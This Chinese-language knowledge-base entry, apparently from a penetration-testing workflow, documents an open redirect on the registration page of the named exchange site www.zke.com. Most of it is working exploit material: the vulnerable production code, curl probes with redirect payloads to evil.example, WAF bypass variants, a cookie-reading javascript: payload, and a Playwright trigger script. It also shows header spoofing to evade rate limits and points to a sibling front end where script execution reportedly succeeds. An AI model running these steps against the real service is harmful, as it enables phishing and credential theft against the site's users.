# www.zke.com 注册页 ?return= 开放跳转（javascript: 被封死）

## 一句话
`www.zke.com/en_US/register?return=<URL>`：邮箱注册确认成功（`/fe-ex-api/user/reg_email_confirm` 返回 `code:"0"`）
后，生产 chunk `i493/chunks/6229.b3f1aa7c.js` 的 `registerFun` 把 `return` 解 URL 编码直接赋给
`window.location.href`，只做 `/javascript:/`（去空白 + 转小写）这一条过滤 → 任意外部 URL 全放行（开放跳转），
`javascript:` 因前端过滤 + Cloudflare WAF 关键字 403 双重拦截而不可执行。

> 与同产品的 OTC 前端 `mco.zke.com`（kb code `zke-mco-register-return-param-unescape-location-href-js-sche`，id 23402）
> 是**同一后端确认接口 + 不同前端副本**：mco 侧无过滤，可 `javascript:` 同源执行（high）；www 侧有过滤，只有开放跳转（medium）。

## 前置条件
1. 受害者拿到一条带 `return=<外部URL>` 的 www 注册页链接，并**在同一标签页内完成邮箱注册确认**（跳转只在 code 0 后发生）。
2. 验证者要跑真实链路时需要：可读邮箱 + Turnstile 一次性 token + `X-Forwarded-For` 伪造绕注册 IP 频控（与 mco 侧同套路）。
3. 目标走 Cloudflare：外部 `https://` 型 return 放行；含 `javascript:` 关键字的 return 一律 403。

## Step 1 · 静态判据（生产 chunk，30 秒）
拉注册页 HTML 找 `i493/chunks/*.js`（本例 `6229.b3f1aa7c.js`，配套 `2025.76867dbc.js`），grep `registerFun`：

```js
var e = t.code.toString();
if ("0" === e) {
  // ... 提示语等
  var s = this.getQueryParam("return");
  // ...
  } else if (s && "1753" !== this.companyId.toString()) {
    var o = window.decodeURIComponent(s),
        n = o.replace(/\s+/g, "").toLowerCase();
    /javascript:/.test(n) && (o = "/");
    window.location.href = o;      // ← sink：无协议/域名白名单
  }
}
```

判据：`location.href = o` 上游只有 `/javascript:/` 一种校验，没有 `startsWith('http')`、没有白名单域比较
→ 外部域、`//`、`\\`、userinfo（`https://www.zke.com@evil`）全部可达。

## Step 2 · WAF 投递面（curl 状态矩阵）
```bash
# 放行（200）：外部 https 型 / 协议相对 / 反斜杠
curl -s -o /dev/null -w '%{http_code}\n' \
  'https://www.zke.com/en_US/register?return=https%3A%2F%2Fexample.com%2Fzke-www-e2e-canary'   # 200
curl -s -o /dev/null -w '%{http_code}\n' \
  'https://www.zke.com/en_US/register?return=%2F%2Fevil.example%2Fx'                            # 200
curl -s -o /dev/null -w '%{http_code}\n' \
  'https://www.zke.com/en_US/register?return=%5C%5Cevil.example%2Fx'                            # 200

# 拦截（403，Cloudflare）：任何 javascript: 变体
#   ?return=javascript%3Aalert(1)  /  JaVaScRiPt%3A  /  %6a%61%76%61%73%63%72%69%70%74%3A
#   %256a...%253A（双编码） / java%09%3A  / java%0dscript%3A   → 均 403
```
判据：外部 URL 200 = 投递可用；`javascript:` 全 403 = 网络层先挡住一层。

## Step 3 · 前端触发验证（Playwright，不必真发信）
加载真实注册页后注入 query 并直调生产 `registerFun`（等价于 confirm 成功回调）：

```python
page.goto("https://www.zke.com/en_US/register")
page.evaluate("history.replaceState({}, '', '/en_US/register?return=' + encodeURIComponent(payload))")
page.evaluate("""() => {
  const el = document.querySelector('#app') || document.body;
  let v = el.__vue__;
  while (v && !v.registerFun) v = v.$parent;            // 找到挂 registerFun 的组件
  v.registerFun({code: '0', data: {token: 'x'}});       // code 0 分支
}""")
page.wait_for_timeout(3000)
print(page.url)
```

实测 FINAL url（matrix.py，`/opt/artex/data/tasks/11/i5592/`）：

| return 值 | FINAL url |
|---|---|
| `https://example.com/zke-www-e2e-canary` | 同（真实离开 www.zke.com） |
| `//example.com/zke-www-e2e-canary` | `https://example.com/zke-www-e2e-canary` |
| `\\example.com/zke-www-e2e-canary` | `https://example.com/zke-www-e2e-canary` |
| `https://www.zke.com@example.com/zke-www-e2e-canary` | `https://example.com/zke-www-e2e-canary` |
| `javascript:document.body.setAttribute('data-zzq','JSEXEC:'+document.cookie)` | `https://www.zke.com/`（被置 "/"），`data-zzq=null` |

`javascript:` 绕过尝试同测无执行：`JaVaScRiPt:`、`java\t/java\n script:`、`&#x6a;avascript:`、
`\u006aavascript:`、`java\u0000script:` 全部被前端中和。

## Step 4 · 门控对照（证明以 code 0 为前置）
用错码调确认接口，观察页面不跳：
```
POST /fe-ex-api/user/reg_email_confirm  Content-Type: application/json
（axios params: token=<注册 token>&emailCode=<错误码>）
→ {"code":"10003"}   // registerFun 收到 10003，页面停留 . 无跳转
```
正确码时为 `{"code":"0","msg":"success","data":{"token":"<会话 token>","uid":...}}` → 进入跳转分支。
（cw2.py，两次错码均 10003。）

## 真实链路（可选，全 code-0 端到端）
与 mco 侧同源后端，步骤可复用 kb id 23402 的 Step 2/3，仅宿主换成 `www.zke.com`：
```
POST /fe-ex-api/encrypt/user/reg_email_chk_info   # X-Forwarded-For 伪造 + Turnstile 一次性 token → data.token
POST /fe-ex-api/v4/common/emailValidCode          # {"token":..., "operationType":"1"} 发信
POST /fe-ex-api/user/reg_email_confirm?token=<REG_TOKEN>&emailCode=<6位码>
```
本次 www 侧仅验证到「签发 token + 发信成功」，自动取码被平台策略拦，未再跑一次纯 code-0 全程。

## 失败时的常见原因
| 现象 | 原因 |
|---|---|
| 注册页 403 | payload 里带了 `javascript:`、`{}`、`alert(` 等关键字，被 Cloudflare 关键字规则拦 |
| registerFun 不跳转 | 传入 code 不是字符串 `'0'`（如 number 0 或 `10003`），或 companyId 为 1753 |
| FINAL url 仍是 `/` | return 里含 `javascript:`（前端 `/javascript:/` 命中后置 "/"） |
| 无跳转也无提示 | 是「手机号注册/其它分支」入口，`return` 只在邮箱注册确认回调里被消费 |
| 真实注册拿不到验证码 | 邮箱不可读 / 验证码过期 / REG_TOKEN 失效 / Turnstile token 复用（须每次 render 现取） |

## 影响与边界
- **成立**：注册确认成功后把用户送到任意外部域 → 钓鱼页、假「注册成功请重新登录」收集凭据、品牌滥用。
- **不成立（已证否）**：www 侧 `javascript:` 同源 JS 执行。前端过滤 + WAF 双层，任何编码变体都不执行；要同源 JS 请换 `mco.zke.com` 副本（kb 23402）。
- 依赖受害者在带 payload 的页面完成一次真实注册确认，非零交互。